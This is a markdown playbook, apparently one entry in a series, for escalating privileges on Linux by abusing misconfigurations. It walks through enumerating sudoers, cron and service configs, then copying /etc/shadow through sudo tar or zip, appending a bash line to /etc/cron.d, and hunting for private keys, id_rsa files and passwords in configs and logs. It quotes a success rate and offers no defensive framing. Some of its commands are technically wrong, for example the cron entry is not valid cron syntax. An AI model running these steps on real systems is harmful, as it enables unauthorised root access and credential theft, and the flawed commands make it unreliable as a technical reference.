# Method 10: Configuration Misconfiguration (Intermediate - 15-30 min)

## 🎯 Overview
Exploit system misconfigurations for privilege escalation.

## 🔑 Prerequisites
- System enumeration skills
- Configuration analysis knowledge
- Linux system basics

## 🛠️ Steps

### Step 1: Configuration Discovery
```bash
# Check system configurations
ls -la /etc/
find /etc/ -name "*.conf" 2>/dev/null
find /etc/ -name "*.config" 2>/dev/null
```

### Step 2: Common Misconfigurations

#### Method A: Sudoers Analysis
```bash
# Check sudo configurations
cat /etc/sudoers
ls -la /etc/sudoers.d/
cat /etc/sudoers.d/maintenance-vim

# Look for misconfigurations
# - Wildcard permissions
# - Passwordless sudo
# - Command aliases
```

#### Method B: Cron Job Analysis
```bash
# Check scheduled tasks
cat /etc/crontab
ls -la /etc/cron.*
cat /etc/cron.d/*

# Look for writable scripts
find /etc/cron.* -type f -writable
```

#### Method C: Service Configuration
```bash
# Check service configs
cat /etc/ssh/sshd_config
cat /etc/vsftpd.conf
cat /etc/samba/smb.conf

# Look for:
# - Weak permissions
# - Default passwords
# - Anonymous access
```

### Step 3: Exploit Misconfigurations

#### Method A: Sudoers Wildcard
```bash
# If wildcard sudo found
sudo tar -cf /tmp/exploit.tar /etc/shadow
# Or
sudo zip /tmp/exploit.zip /etc/shadow
```

#### Method B: Cron Job Abuse
```bash
# If writable cron script found
echo "/bin/bash -p" >> /etc/cron.d/malicious
# Wait for cron execution
```

#### Method C: Service Configuration Abuse
```bash
# Use discovered misconfigurations
# Example: weak SSH keys
# Example: anonymous FTP write access
# Example: world-writable configs
```

### Step 4: Information Gathering
```bash
# Check for sensitive files
find / -name "*.conf" -exec grep -l "password" {} \;
find / -name "*.key" -o -name "*.pem"
find / -name "id_rsa*" 2>/dev/null

# Check logs for credentials
grep -i "password\|pass\|secret" /var/log/*.log
```

### Step 5: Combine with Other Methods
```bash
# Use misconfig info for:
# - Better password spraying
# - Targeted privilege escalation
# - Service exploitation
```

## 📊 Success Rate
- **Difficulty**: Intermediate
- **Success Rate**: 65%
- **Time Required**: 15-30 minutes

## 💡 Tips
- Check `/etc/sudoers.d/` for custom rules
- Look for world-writable configuration files
- Check cron jobs for privilege escalation
- Service configs often contain credentials

## ⚠️ Notes
- Misconfigurations vary by system
- Often combined with other techniques
- May require root access to fully exploit
- Success depends on specific configuration
